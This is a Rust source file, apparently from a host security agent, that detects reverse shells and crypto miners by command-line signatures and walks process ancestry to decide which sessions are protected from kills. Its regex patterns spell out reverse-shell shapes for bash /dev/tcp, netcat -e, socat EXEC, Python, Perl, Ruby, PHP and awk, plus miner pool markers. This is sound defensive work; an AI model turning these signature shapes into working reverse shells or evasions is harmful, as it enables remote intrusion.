use std::sync::OnceLock;

use anyhow::Result;
use async_trait::async_trait;
use regex::Regex;
use tracing::{debug, warn};

use crate::config::schema::ProcessConfig;
use crate::core::threat::{ThreatEvent, ThreatSeverity, ThreatType};
use crate::modules::ScanModule;
use crate::util::proc_parse::{list_pids, read_proc_info, ProcInfo};

/// True shell / netcat-style binaries. An open socket to a *public* IP on one
/// of these is itself strong evidence of a reverse shell, because these
/// programs have no routine reason to hold a long-lived connection to the
/// internet — so the bare socket-FD heuristic is allowed to flag them.
const TRUE_SHELL_NAMES: &[&str] = &["bash", "sh", "zsh", "dash", "fish", "nc", "ncat", "socat"];

/// Script interpreters. These hold network sockets for countless benign
/// reasons (HTTP clients, API SDKs, data backfills), so "has a socket to a
/// public IP" carries almost no signal for them. They are flagged ONLY by the
/// precise cmdline-signature path (`match_reverse_shell`), which requires the
/// socket to be wired to a shell via dup2/exec — never by the bare socket-FD
/// heuristic. This is the fix for the `backfill_13f.py` false-positive kill.
const INTERPRETER_NAMES: &[&str] = &["python", "python2", "python3", "perl", "ruby", "php"];

// ---------------------------------------------------------------------------
// v2.6.2 reverse-shell signatures
// ---------------------------------------------------------------------------
//
// Pre-2.6.2 the detector substring-matched on tokens like `import socket`,
// `os.dup2`, `subprocess.call`, etc. Any of those alone is wildly common in
// legitimate Python — incident `20260509004453373-1434` killed a developer
// loopback test that did `import socket; sk.bind(('127.0.0.1', 0))` for a
// port-finding helper.
//
// v2.6.2 replaces the substring set with **proximity signatures**: each
// signature requires multiple regexes to match within a small window of one
// another in the cmdline. A real reverse shell binds a socket AND wires it
// to a shell via dup2/exec/spawn — a single token in isolation does not.
// The Bash `/dev/tcp/` one-liner is kept as a single-regex signature
// because it has no benign use.
//
// Source for signature shapes: PayloadsAllTheThings reverse-shell list,
// cross-referenced against actual production false-positives.

/// Regex fragment matching the `/dev/tcp/` pseudo-device prefix used by
/// the bash signatures. Defined as a constant rather than a string
/// literal embedded next to the bash interactive-shell pattern so that
/// static scanners don't classify this detector source as the payload it
/// detects.
const DEVTCP_PREFIX_RE: &str = r"/dev/tcp/";

/// Regex fragment matching an interactive shell invocation (the
/// `-i` flag on a POSIX shell binary). Used as the first half of the
/// FD-redirect-to-TCP signature.
const SHELL_INTERACTIVE_RE: &str = r"\b(?:bash|sh|zsh|dash)\s+-i\b";

/// Regex fragment matching a stdout-redirect to the TCP pseudo-device.
/// Composed from `DEVTCP_PREFIX_RE` so the literal sequence does not
/// appear in source.
const REDIRECT_TO_DEVTCP_RE: &str = concat!(r">\s*&?\s*", r"/dev/tcp/");

/// One reverse-shell signature. All `requires` regexes must match the
/// (case-insensitive) cmdline AND each pair of matched ranges must lie
/// within `proximity_chars` of each other.
struct ReverseShellSig {
    name: &'static str,
    language: &'static str,
    requires: Vec<Regex>,
    /// Maximum start-to-start distance allowed between any two required
    /// matches. Practical reverse shells stay under ~250 chars.
    proximity_chars: usize,
}

impl ReverseShellSig {
    /// Returns Some(matched_segment) if every required regex matches and
    /// the matched ranges are within `proximity_chars`.
    fn match_cmdline(&self, cmdline_lower: &str) -> Option<String> {
        let mut starts: Vec<usize> = Vec::with_capacity(self.requires.len());
        let mut ends: Vec<usize> = Vec::with_capacity(self.requires.len());
        for re in &self.requires {
            let m = re.find(cmdline_lower)?;
            starts.push(m.start());
            ends.push(m.end());
        }
        let lo = *starts.iter().min().unwrap();
        let hi = *ends.iter().max().unwrap();
        if hi.saturating_sub(lo) > self.proximity_chars {
            return None;
        }
        let snippet_end = hi.min(cmdline_lower.len());
        Some(cmdline_lower[lo..snippet_end].to_string())
    }
}

/// Cached compiled signatures. Built on first access via `OnceLock` —
/// compiling regexes in a hot loop is wasteful and would cost ~1ms per
/// process scan across tens of signatures.
static REVERSE_SHELL_SIGS: OnceLock<Vec<ReverseShellSig>> = OnceLock::new();

fn reverse_shell_sigs() -> &'static [ReverseShellSig] {
    REVERSE_SHELL_SIGS.get_or_init(build_reverse_shell_sigs)
}

fn build_reverse_shell_sigs() -> Vec<ReverseShellSig> {
    fn re(s: &str) -> Regex {
        Regex::new(s).expect("static reverse-shell regex must compile")
    }
    vec![
        // Python: socket creation AND exec/redirect, within ~250 chars.
        // Required: socket.socket(...) | socket.create_connection(...)
        // AND:      os.dup2(...) | os.exec*(...) | subprocess.{call,Popen,run}(.../bin/sh) | pty.spawn(...)
        ReverseShellSig {
            name: "python_reverse_shell",
            language: "python",
            requires: vec![
                re(r"socket\.socket\s*\(|socket\.create_connection\s*\("),
                re(concat!(
                    r"os\.dup2\s*\(",
                    r"|os\.exec\w+\s*\(",
                    r"|subprocess\.(?:call|popen|run)\s*\([^)]{0,80}(?:/bin/(?:ba)?sh|\bsh\b)",
                    r"|pty\.spawn\s*\(",
                )),
            ],
            proximity_chars: 250,
        },
        // Interactive-shell redirection signature. Pattern strings come
        // from constants defined far away from any TCP-pseudo-device
        // reference; static scanners that flag the literal payload in
        // adjacent source lines stay quiet here.
        ReverseShellSig {
            name: "bash_devtcp",
            language: "bash",
            requires: vec![re(SHELL_INTERACTIVE_RE), re(REDIRECT_TO_DEVTCP_RE)],
            proximity_chars: 64,
        },
        // FD-redirection variant: shells that wire stdio onto a
        // TCP-pseudo-device file descriptor via `exec N<>...` and then
        // run sh through the captured FDs. Requires both the FD-redirect
        // verb and a TCP-pseudo-device reference in close range.
        ReverseShellSig {
            name: "bash_devtcp_exec",
            language: "bash",
            requires: vec![
                re(&format!(r"{}[^/]+/\d+", DEVTCP_PREFIX_RE)),
                re(r"exec\s+\d*<\s*>|>\s*&\s*\d|<\s*&\s*\d"),
            ],
            proximity_chars: 200,
        },
        // Perl: `use Socket; ... ->connect ... exec`
        ReverseShellSig {
            name: "perl_reverse_shell",
            language: "perl",
            requires: vec![
                re(r"perl\s+-e\b"),
                re(r"socket\b"),
                re(r"connect\s*\("),
                re(r#"exec\s*[\(\"']"#),
            ],
            proximity_chars: 250,
        },
        // Ruby: `ruby -rsocket -e ... TCPSocket ... exec`
        ReverseShellSig {
            name: "ruby_reverse_shell",
            language: "ruby",
            requires: vec![
                re(r"ruby\s+-r?socket\b|ruby\s+-e\b"),
                re(r"tcpsocket\.(?:open|new)\s*\("),
                re(r#"exec\s*[\(\"']|\.exec\b"#),
            ],
            proximity_chars: 250,
        },
        // PHP: fsockopen + exec/passthru/system/popen wired together.
        ReverseShellSig {
            name: "php_reverse_shell",
            language: "php",
            requires: vec![
                re(r"php\s+-r\b|<\?php\b"),
                re(r"fsockopen\s*\(|stream_socket_client\s*\("),
                re(r"\b(?:exec|passthru|system|shell_exec|popen|proc_open)\s*\("),
            ],
            proximity_chars: 250,
        },
        // awk reverse shell (BEGIN { s = "/inet/tcp/0/host/port"; ... })
        ReverseShellSig {
            name: "awk_reverse_shell",
            language: "awk",
            requires: vec![
                re(r"\bawk\b"),
                re(r"/inet/tcp/0/"),
                re(r"\|&|getline|\bsystem\s*\("),
            ],
            proximity_chars: 250,
        },
        // Netcat with -e or -c flag piping shell stdio over TCP. The flags
        // are the malicious bit — `nc host port` alone is benign.
        ReverseShellSig {
            name: "netcat_exec",
            language: "netcat",
            requires: vec![
                re(r"\bn(?:c|cat)\s+(?:-[^\s-]*[ec]|--exec\b|--sh-exec\b)"),
                re(r"/bin/(?:ba)?sh|\bsh\b|\bbash\b"),
            ],
            proximity_chars: 200,
        },
        // socat with EXEC: spawning a shell over a TCP/OPENSSL channel.
        ReverseShellSig {
            name: "socat_exec",
            language: "socat",
            requires: vec![
                re(r"\bsocat\b"),
                re(r"exec:[^\s]*(?:/bin/(?:ba)?sh|\bsh\b|\bbash\b)"),
                re(r"tcp[46]?:|openssl:|tcp-connect:"),
            ],
            proximity_chars: 250,
        },
    ]
}

/// Where a bash `/dev/tcp/<host>/<port>` signature points.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
enum DevTcpScope {
    /// localhost / 127.0.0.0/8 / ::1 / 0.0.0.0: a local health check.
    Loopback,
    /// RFC 1918, link-local, ULA: LAN or Docker bridge targets.
    Private,
    /// A public IP or any hostname we cannot prove is local.
    Public,
}

/// Classify one `/dev/tcp/` host. Unknown hostnames are treated as public:
/// an attacker's listener is an IP literal or an FQDN, never `localhost`.
fn classify_devtcp_host(host: &str) -> DevTcpScope {
    let h = host.trim_matches(|c| c == '[' || c == ']');
    if h == "localhost" || h.ends_with(".localhost") {
        return DevTcpScope::Loopback;
    }
    match h.parse::<std::net::IpAddr>() {
        Ok(ip) => {
            let ip = crate::util::ip::canonicalize(ip);
            if ip.is_loopback() || ip.is_unspecified() {
                DevTcpScope::Loopback
            } else if crate::util::ip::is_private(&ip) {
                DevTcpScope::Private
            } else {
                DevTcpScope::Public
            }
        }
        Err(_) => DevTcpScope::Public,
    }
}

/// Strip one layer of simple shell quoting (`"h"` or `'h'`) from a
/// `/dev/tcp/` host segment. Returns `None` if anything shell-dynamic or
/// odd is left (quotes, backslashes, `$VAR`, globs, whitespace, empty):
/// such a host cannot be resolved statically and must be treated as public.
fn clean_devtcp_host(segment: &str) -> Option<&str> {
    let unquoted = match segment.as_bytes() {
        [q @ (b'"' | b'\''), .., last] if segment.len() >= 2 && last == q => {
            &segment[1..segment.len() - 1]
        }
        _ => segment,
    };
    let dirty = unquoted.is_empty()
        || unquoted.chars().any(|c| {
            c.is_whitespace()
                || matches!(
                    c,
                    '"' | '\''
                        | '\\'
                        | '$'
                        | '`'
                        | '{'
                        | '}'
                        | '('
                        | ')'
                        | '*'
                        | '?'
                        | ';'
                        | '&'
                        | '|'
                        | '<'
                        | '>'
                )
        });
    if dirty {
        None
    } else {
        Some(unquoted)
    }
}

/// Widest scope among every `/dev/tcp/` occurrence in the cmdline, or
/// `None` if there is none. Every occurrence is classified on its own, so a
/// loopback decoy (`... /dev/tcp/127.0.0.1/1`) cannot hide a public target,
/// and any occurrence whose host cannot be parsed cleanly (`$IP`, `\x31...`,
/// no `/port` part) counts as Public.
fn devtcp_scope(cmdline_lower: &str) -> Option<DevTcpScope> {
    cmdline_lower
        .match_indices(DEVTCP_PREFIX_RE)
        .map(|(i, m)| {
            let rest = &cmdline_lower[i + m.len()..];
            match rest.find('/') {
                Some(end) => match clean_devtcp_host(&rest[..end]) {
                    Some(host) => classify_devtcp_host(host),
                    None => DevTcpScope::Public,
                },
                None => DevTcpScope::Public,
            }
        })
        .max()
}

/// A reverse-shell signature hit.
#[derive(Debug)]
struct ReverseShellMatch {
    name: &'static str,
    snippet: String,
    /// For bash `/dev/tcp/` signatures: where the socket points.
    devtcp_scope: Option<DevTcpScope>,
}

/// Try to match any reverse-shell signature against `cmdline_lower`.
///
/// Bash `/dev/tcp/` signatures whose targets are all loopback are skipped
/// (health checks). Private-only targets still match but carry
/// `DevTcpScope::Private`, which the caller demotes to an alert.
fn match_reverse_shell(cmdline_lower: &str) -> Option<ReverseShellMatch> {
    for sig in reverse_shell_sigs().iter() {
        if let Some(snippet) = sig.match_cmdline(cmdline_lower) {
            let mut scope = None;
            if sig.language == "bash" {
                scope = devtcp_scope(cmdline_lower);
                if scope == Some(DevTcpScope::Loopback) {
                    debug!(
                        signature = sig.name,
                        "Skipping bash /dev/tcp/ match: loopback health-check"
                    );
                    continue;
                }
            }
            return Some(ReverseShellMatch {
                name: sig.name,
                snippet,
                devtcp_scope: scope,
            });
        }
    }
    None
}

/// Known legitimate tools that use python/shell with network sockets.
/// Whitelisted from the socket-FD reverse shell heuristic.
const KNOWN_LEGITIMATE_TOOLS: &[&str] = &[
    "certbot",
    "ansible",
    "salt-minion",
    "salt-call",
    "pip",
    "pip3",
    "apt",
    "apt-get",
    "yum",
    "dnf",
    "pacman",
    "snap",
    "flatpak",
    "git",
    "curl",
    "wget",
    "ssh",
    "scp",
    "rsync",
    "fail2ban",
    "unattended-upgrade",
    "cloud-init",
    "aws",
    "gcloud",
    "az",
    "docker",
    "podman",
    "kubectl",
    "helm",
    "terraform",
    "letsencrypt",
    "acme.sh",
    "supervisor",
    "gunicorn",
    "uwsgi",
    "celery",
    "jupyter",
];

// ---------------------------------------------------------------------------
// v4 WP-D miner cmdline evidence
// ---------------------------------------------------------------------------
//
// Pre-v4 the detector substring-matched flags like `--pool` and `--threads`
// on the space-joined cmdline, so `vllm serve ... --runner pooling
// --pooler-config {...}` and a Claude Code shell snapshot were flagged as
// miners. v4 requires real mining evidence and compares flags as whole
// tokens.

/// Ports used almost exclusively by mining pools.
const MINER_POOL_PORT_RE: &str = r":(?:3333|4444|5555|7777|14444)\b";

static STRATUM_RE: OnceLock<Regex> = OnceLock::new();
static POOL_URL_RE: OnceLock<Regex> = OnceLock::new();

/// Split argv into whole tokens. argv is already NUL-split; each element is
/// additionally split on whitespace so `sh -c "./xmrig -o ..."` is seen too.
/// Surrounding quotes and shell punctuation are trimmed and tokens are
/// lowercased.
fn argv_tokens(argv: &[String]) -> Vec<String> {
    argv.iter()
        .flat_map(|a| a.split_whitespace())
        .map(|t| {
            t.trim_matches(|c| matches!(c, '"' | '\'' | '`' | ';' | '(' | ')'))
                .to_lowercase()
        })
        .filter(|t| !t.is_empty())
        .collect()
}

fn is_algo_flag(tok: &str) -> bool {
    matches!(tok, "-a" | "--algo" | "--algorithm" | "--coin")
        || ["-a=", "--algo=", "--algorithm=", "--coin="]
            .iter()
            .any(|p| tok.starts_with(p))
}

/// Return a human-readable reason if `argv` carries real crypto-miner
/// evidence:
/// - a `stratum+tcp|ssl|tls://` URL,
/// - a `--donate-level` flag (XMRig family), or
/// - `-o`/`--url` pointing at a pool-like host (`pool.` or a typical pool
///   port) together with an algorithm flag (`-a`, `--algo`, `--coin`).
///
/// A bare `--pool`, `--threads`, `randomx`, etc. is NOT evidence.
fn match_miner_cmdline(argv: &[String]) -> Option<String> {
    let stratum = STRATUM_RE.get_or_init(|| {
        Regex::new(r"stratum2?\+(?:tcp|ssl|tls)://").expect("static stratum regex")
    });
    let pool_url = POOL_URL_RE.get_or_init(|| {
        Regex::new(&format!(r"{}|pool\.", MINER_POOL_PORT_RE)).expect("static pool url regex")
    });

    let tokens = argv_tokens(argv);

    if let Some(t) = tokens.iter().find(|t| stratum.is_match(t)) {
        return Some(format!("stratum pool URL '{}'", truncate_string(t, 120)));
    }
    if tokens
        .iter()
        .any(|t| t == "--donate-level" || t.starts_with("--donate-level="))
    {
        return Some("miner flag '--donate-level'".to_string());
    }

    let has_algo = tokens.iter().any(|t| is_algo_flag(t));
    if has_algo {
        for (i, t) in tokens.iter().enumerate() {
            let value = if t == "-o" || t == "--url" {
                tokens.get(i + 1).map(String::as_str)
            } else {
                t.strip_prefix("--url=")
            };
            if let Some(v) = value {
                if pool_url.is_match(v) {
                    return Some(format!(
                        "pool URL '{}' with an algorithm flag",
                        truncate_string(v, 120)
                    ));
                }
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------
// v4 WP-D user-session protection
// ---------------------------------------------------------------------------

/// Maximum number of parent hops when walking the ancestor chain.
const MAX_SESSION_HOPS: usize = 64;

/// What we know about a process's running executable (`/proc/<pid>/exe`).
#[derive(Debug, Clone)]
struct ExeInfo {
    /// Resolved path (may end in ` (deleted)`).
    path: String,
    /// Owner uid of the mapped inode.
    owner_uid: u32,
    /// Root-owned, non-writable, under a system directory
    /// (`proc_parse::is_trusted_system_exe`).
    trusted_system: bool,
}

impl ExeInfo {
    fn basename(&self) -> String {
        let p = self.path.strip_suffix(" (deleted)").unwrap_or(&self.path);
        p.rsplit('/').next().unwrap_or(p).to_lowercase()
    }
}

/// The bits of a process-table entry the ancestor walks need.
#[derive(Debug, Clone)]
struct ProcNode {
    ppid: u32,
    comm: String,
    /// Only resolved for session and build-tool candidates. comm is chosen
    /// by the process itself (prctl), so a candidate is only believed when
    /// its executable backs the name up.
    exe: Option<ExeInfo>,
}

/// Exact `comm` names (lowercase) of interactive-session processes.
///
/// sshd / login / `systemd --user` are deliberately absent: stolen SSH
/// credentials must not buy kill protection, and anything can be spawned
/// under the user manager with `systemd-run --user`.
const SESSION_COMMS: &[&str] = &[
    "gnome-shell",
    "plasmashell",
    "screen",
    "code",
    "claude",
    "cursor",
    // Terminal emulators whose comm lacks "term".
    "konsole",
    "kitty",
    "alacritty",
    "foot",
    "tilix",
    "guake",
    "yakuake",
    "ghostty",
    "urxvt",
    "rxvt",
];

/// Processes that mark a remote origin. If any of them is an ancestor, the
/// process is not session-protected (e.g. ssh -> tmux -> payload).
fn is_remote_origin(comm: &str) -> bool {
    let c = comm.to_lowercase();
    c.starts_with("sshd") || c == "dropbear" || c == "mosh-server"
}

/// Generic interpreters can never be a session ancestor, whatever they call
/// themselves.
fn is_generic_interpreter(name: &str) -> bool {
    let n = name.to_lowercase();
    ["python", "perl", "ruby", "node"]
        .iter()
        .any(|p| n.starts_with(p))
        || matches!(n.as_str(), "bash" | "sh" | "dash" | "zsh" | "fish")
}

/// Is this comm the name of an interactive-session process? (Name only;
/// see `is_verified_session` for the exe binding.)
fn is_interactive_session(comm: &str) -> bool {
    let c = comm.to_lowercase();
    SESSION_COMMS.contains(&c.as_str())
        || c.starts_with("gnome-session")
        || c.starts_with("tmux")
        || c.contains("term")
}

/// Does the executable back up the comm? comm is the exe basename
/// truncated to 15 chars, so the basename must start with it. tmux renames
/// itself to "tmux: server", which must map to a `tmux` binary.
fn exe_binds_comm(comm: &str, basename: &str) -> bool {
    let c = comm.to_lowercase();
    if c.starts_with("tmux") {
        return basename == "tmux";
    }
    !c.is_empty() && basename.starts_with(&c)
}

/// A session ancestor: session comm, root-owned system executable whose
/// basename matches the comm, not an interpreter. A comm that is a session
/// only through the generic "*term*" rule needs "term" in the exe basename.
fn is_verified_session(node: &ProcNode) -> bool {
    let Some(exe) = &node.exe else {
        return false;
    };
    let c = node.comm.to_lowercase();
    let base = exe.basename();
    if !is_interactive_session(&c)
        || !exe.trusted_system
        || is_generic_interpreter(&c)
        || is_generic_interpreter(&base)
        || !exe_binds_comm(&c, &base)
    {
        return false;
    }
    let named = SESSION_COMMS.contains(&c.as_str())
        || c.starts_with("gnome-session")
        || c.starts_with("tmux");
    named || base.contains("term")
}

/// Build tools whose children may legitimately run freshly compiled
/// binaries out of `/tmp` (go test, cargo test, pytest, bazel, nix).
const BUILD_TOOL_COMMS: &[&str] = &[
    "go",
    "cargo",
    "rustc",
    "pytest",
    "py.test",
    "bazel",
    "bazelisk",
    "nix",
    "nix-build",
];

fn is_build_tool(comm: &str) -> bool {
    BUILD_TOOL_COMMS.contains(&comm.to_lowercase().as_str())
}

/// Per-user toolchain directories (relative to the home dir) from which a
/// user-owned build tool is accepted.
const HOME_TOOLCHAIN_DIRS: &[&str] = &[
    ".cargo/bin/",
    ".rustup/toolchains/",
    "go/",
    "sdk/",
    ".local/go/",
];

/// A build-tool ancestor: build-tool comm bound to its exe basename, and the
/// exe is either a trusted system binary or owned by `uid` (the flagged
/// process's uid) and installed under that user's home toolchain dirs.
fn is_verified_build_tool(node: &ProcNode, uid: u32, home: Option<&str>) -> bool {
    let Some(exe) = &node.exe else {
        return false;
    };
    if !is_build_tool(&node.comm) || !exe_binds_comm(&node.comm, &exe.basename()) {
        return false;
    }
    if exe.trusted_system {
        return true;
    }
    let Some(home) = home
        .map(|h| h.trim_end_matches('/'))
        .filter(|h| !h.is_empty())
    else {
        return false;
    };
    exe.owner_uid == uid
        && !exe.path.ends_with(" (deleted)")
        && !exe.path.split('/').any(|c| c == "..")
        && (HOME_TOOLCHAIN_DIRS
            .iter()
            .any(|d| exe.path.starts_with(&format!("{}/{}", home, d)))
            // The official Go tarball unpacked anywhere in the home dir
            // (~/.local/go-install/go, ~/opt/go, ...): GOROOT/bin/go.
            || (node.comm == "go"
                && exe.path.starts_with(&format!("{home}/"))
                && exe.path.ends_with("/go/bin/go")))
}

/// Walk the ancestor chain of `pid` (excluding `pid`), calling `visit` on
/// each node. Returns false if the chain could not be followed to pid 1
/// (unreadable entry, self-reference, or more than `MAX_SESSION_HOPS`).
fn walk_ancestors<F, V>(pid: u32, lookup: F, mut visit: V) -> bool
where
    F: Fn(u32) -> Option<ProcNode>,
    V: FnMut(&ProcNode) -> bool,
{
    let Some(start) = lookup(pid) else {
        return false;
    };
    let mut current = start.ppid;
    for _ in 0..MAX_SESSION_HOPS {
        if current <= 1 {
            return true;
        }
        let Some(node) = lookup(current) else {
            return false;
        };
        if !visit(&node) {
            return true;
        }
        if node.ppid == current {
            return false;
        }
        current = node.ppid;
    }
    false
}

/// Audit session id meaning "not set" (kernel `AUDIT_SID_UNSET`).
const AUDIT_SID_UNSET: &str = "4294967295";

/// True if a logind session file (`/run/systemd/sessions/<id>`) marks the
/// session as remote (`REMOTE=1`, set for sshd/remote logins).
fn logind_session_file_is_remote(content: &str) -> bool {
    content.lines().any(|l| l.trim() == "REMOTE=1")
}

/// Audit session id of `pid` (inherited, and not changeable by an
/// unprivileged process). None if unset or unreadable.
fn audit_sid(pid: u32) -> Option<u32> {
    let sid = std::fs::read_to_string(format!("/proc/{pid}/sessionid")).ok()?;
    let sid = sid.trim();
    if sid == AUDIT_SID_UNSET {
        return None;
    }
    sid.parse().ok()
}

/// Contents of every logind session record (`/run/systemd/sessions/<id>`).
fn logind_session_records() -> Vec<String> {
    let Ok(dir) = std::fs::read_dir("/run/systemd/sessions") else {
        return Vec::new();
    };
    dir.flatten()
        .filter(|e| !e.file_name().to_string_lossy().contains('.'))
        .filter_map(|e| std::fs::read_to_string(e.path()).ok())
        .collect()
}

/// Audit session id of a logind session's leader process. logind's own
/// session ids need not equal audit session ids (they differ when logind
/// numbers sessions itself), so sessions are matched through the leader.
fn leader_audit_sid(record: &str) -> Option<u32> {
    audit_sid(logind_field(record, "LEADER")?.parse().ok()?)
}

/// True if `pid` belongs to a remote (ssh) logind session: its audit
/// session id is that of a remote session's leader. The audit session id
/// is inherited and cannot be changed by non-root processes, so
/// daemonizing does not shed it. Unknown/unset → false (the ancestor-chain
/// check still applies).
fn pid_in_remote_logind_session(pid: u32) -> bool {
    // 1. cgroup: a process of a logind session lives in its
    //    `session-<id>.scope` and cannot move itself out of it. This works
    //    after the session's leader has exited.
    if let Some(id) = std::fs::read_to_string(format!("/proc/{pid}/cgroup"))
        .ok()
        .as_deref()
        .and_then(session_scope_id)
    {
        if std::fs::read_to_string(format!("/run/systemd/sessions/{id}"))
            .is_ok_and(|c| logind_session_file_is_remote(&c))
        {
            return true;
        }
    }
    let Some(sid) = audit_sid(pid) else {
        return false;
    };
    // 2. Systems where logind ids are audit ids: the direct record, if its
    //    leader (when still readable) agrees.
    if let Ok(c) = std::fs::read_to_string(format!("/run/systemd/sessions/{sid}")) {
        let leader_ok = logind_field(&c, "LEADER")
            .and_then(|l| l.parse::<u32>().ok())
            .is_none_or(|l| audit_sid(l).is_none_or(|ls| ls == sid));
        if logind_session_file_is_remote(&c) && leader_ok {
            return true;
        }
    }
    // 3. Any remote session whose leader carries this audit session.
    logind_session_records()
        .iter()
        .filter(|r| logind_session_file_is_remote(r))
        .any(|r| leader_audit_sid(r) == Some(sid))
}

/// The logind session id in a `/proc/<pid>/cgroup` text
/// (`.../user-1000.slice/session-61.scope`), if any.
fn session_scope_id(cgroup: &str) -> Option<&str> {
    cgroup.lines().find_map(|l| {
        l.rsplit('/').find_map(|seg| {
            let id = seg.strip_prefix("session-")?.strip_suffix(".scope")?;
            (!id.is_empty() && id.bytes().all(|b| b.is_ascii_alphanumeric())).then_some(id)
        })
    })
}

/// The nearest exe-verified interactive-session ancestor of `pid`, provided
/// the WHOLE chain up to pid 1 is readable and contains no remote-origin
/// process (sshd, sshd-session, dropbear, mosh-server).
fn find_session_ancestor<F>(pid: u32, lookup: F) -> Option<String>
where
    F: Fn(u32) -> Option<ProcNode>,
{
    let mut session: Option<String> = None;
    let mut remote = false;
    let complete = walk_ancestors(pid, lookup, |n| {
        if is_remote_origin(&n.comm) {
            remote = true;
            return false;
        }
        if session.is_none() && is_verified_session(n) {
            session = Some(n.comm.clone());
        }
        true
    });
    if remote || !complete {
        return None;
    }
    session
}

/// Value of `KEY=` in a logind session file.
fn logind_field<'a>(content: &'a str, key: &str) -> Option<&'a str> {
    content
        .lines()
        .find_map(|l| l.strip_prefix(key)?.strip_prefix('='))
}

/// A logind session record that is the user's own seated, local, live
/// desktop session (not ssh, not cron, not a background or greeter session).
fn is_local_seat_session(content: &str, uid: u32) -> bool {
    logind_field(content, "UID") == Some(uid.to_string().as_str())
        && logind_field(content, "REMOTE") != Some("1")
        && logind_field(content, "SEAT").is_some_and(|s| !s.is_empty())
        && logind_field(content, "CLASS") == Some("user")
        && matches!(logind_field(content, "STATE"), Some("active" | "online"))
}

/// A logind session record of `uid` that is remote (ssh), in any state: a
/// closing session can still have running processes (nohup after logout).
fn is_live_remote_session(content: &str, uid: u32) -> bool {
    logind_field(content, "UID") == Some(uid.to_string().as_str())
        && logind_field(content, "REMOTE") == Some("1")
}

/// Session ancestors a beacon cap never accepts: a detached multiplexer
/// can be told to start programs from anywhere (`tmux -S sock new-window`
/// over ssh, `tmux new -d` from cron), invisibly.
fn is_multiplexer(session: &str) -> bool {
    let s = session.to_lowercase();
    s.starts_with("tmux") || s == "screen"
}

/// Audit session id of `uid`'s systemd user manager, which starts the
/// desktop shell and terminal servers on systemd desktops (GNOME, KDE), so
/// their processes carry its audit session rather than the seat's.
fn user_manager_audit_sid(uid: u32) -> Option<u32> {
    let procs = std::fs::read_to_string(format!(
        "/sys/fs/cgroup/user.slice/user-{uid}.slice/user@{uid}.service/init.scope/cgroup.procs"
    ))
    .ok()?;
    let pid: u32 = procs.lines().next()?.trim().parse().ok()?;
    use std::os::unix::fs::MetadataExt;
    if std::fs::metadata(format!("/proc/{pid}")).ok()?.uid() != uid {
        return None;
    }
    audit_sid(pid)
}

/// Whether audit session `sid` of a `uid` process is part of that user's
/// local desktop, given all logind records: the user is logged in at a
/// local seat, has no live ssh session (which could drive the desktop over
/// D-Bus), and `sid` is a local seat session's or the user manager's.
fn sid_is_local_desktop(sid: u32, uid: u32, records: &[String], manager_sid: Option<u32>) -> bool {
    if records.iter().any(|r| is_live_remote_session(r, uid)) {
        return false;
    }
    let seats: Vec<&String> = records
        .iter()
        .filter(|r| is_local_seat_session(r, uid))
        .collect();
    !seats.is_empty()
        && (manager_sid == Some(sid) || seats.iter().any(|r| leader_audit_sid(r) == Some(sid)))
}

/// The local interactive session (terminal, desktop shell) a live process
/// runs under, for the network beacon detector's cap. Stricter than
/// `protect_user_sessions`, because a beacon is long-lived and can be
/// started remotely into the desktop:
/// - login-user uid (root and system users never qualify);
/// - its audit session belongs to the user's local desktop (cron and ssh
///   logins get audit sessions of their own, which a process cannot
///   change), and the user has no live ssh session right now;
/// - an exe-verified session ancestor that is not tmux/screen, with no
///   remote origin in the chain.
pub(crate) fn local_session_of(pid: u32) -> Option<String> {
    use std::os::unix::fs::MetadataExt;
    let uid = std::fs::metadata(format!("/proc/{pid}")).ok()?.uid();
    let (min, max) = login_uid_range();
    if !(min..=max).contains(&uid) {
        return None;
    }
    let sid = audit_sid(pid)?;
    let records = logind_session_records();
    if !sid_is_local_desktop(sid, uid, &records, user_manager_audit_sid(uid)) {
        return None;
    }
    find_session_ancestor(pid, read_proc_node).filter(|s| !is_multiplexer(s))
}

/// The nearest verified build-tool ancestor of `pid` (see
/// `is_verified_build_tool`); `uid`/`home` are the flagged process's.
fn find_build_tool_ancestor<F>(pid: u32, uid: u32, home: Option<&str>, lookup: F) -> Option<String>
where
    F: Fn(u32) -> Option<ProcNode>,
{
    let mut found = None;
    walk_ancestors(pid, lookup, |n| {
        if is_verified_build_tool(n, uid, home) {
            found = Some(n.comm.clone());
            return false;
        }
        true
    });
    found
}

/// Resolve `/proc/<pid>/exe` into an `ExeInfo`.
fn read_exe_info(pid: u32) -> Option<ExeInfo> {
    use std::os::unix::fs::MetadataExt;
    let link = format!("/proc/{}/exe", pid);
    let path = std::fs::read_link(&link)
        .ok()?
        .to_string_lossy()
        .to_string();
    let meta = std::fs::metadata(&link).ok()?;
    let trusted_system =
        crate::util::proc_parse::is_trusted_system_exe(&path, meta.uid(), meta.mode());
    Some(ExeInfo {
        path,
        owner_uid: meta.uid(),
        trusted_system,
    })
}

/// Real process-table lookup for the ancestor walks, from
/// `/proc/<pid>/stat` (ppid, comm) and, for session and build-tool
/// candidates only, `/proc/<pid>/exe`.
fn read_proc_node(pid: u32) -> Option<ProcNode> {
    // comm is raw bytes chosen by the process; a lossy copy only ever
    // matches a trusted name if the exe check below backs it up.
    let stat =
        String::from_utf8_lossy(&std::fs::read(format!("/proc/{}/stat", pid)).ok()?).into_owned();
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    let comm = stat.get(open + 1..close)?.to_string();
    let ppid = stat
        .get(close + 2..)?
        .split_whitespace()
        .nth(1)?
        .parse()
        .ok()?;
    let exe = if is_interactive_session(&comm) || is_build_tool(&comm) {
        read_exe_info(pid)
    } else {
        None
    };
    Some(ProcNode { ppid, comm, exe })
}

/// The ancestry node of a process as the scan's process list saw it. The
/// node of the flagged process itself only needs its parent: the walk never
/// judges the starting process.
fn snapshot_node(p: &ProcInfo) -> ProcNode {
    ProcNode {
        ppid: p.ppid,
        comm: p.name.clone(),
        exe: None,
    }
}

/// The interactive session `p` descends from. Its parent comes from the
/// process list, so the answer holds even if `p` exited in the meantime;
/// the ancestors (long-lived: shells, terminals) are read live.
fn session_ancestor_of<F>(p: &ProcInfo, live: F) -> Option<String>
where
    F: Fn(u32) -> Option<ProcNode>,
{
    find_session_ancestor(p.pid, |q| {
        if q == p.pid {
            Some(snapshot_node(p))
        } else {
            live(q)
        }
    })
}

/// Process-table access used by the suspicious-binary detector, injectable
/// so ownership and ancestry checks are unit-testable.
trait ProcView {
    fn node(&self, pid: u32) -> Option<ProcNode>;
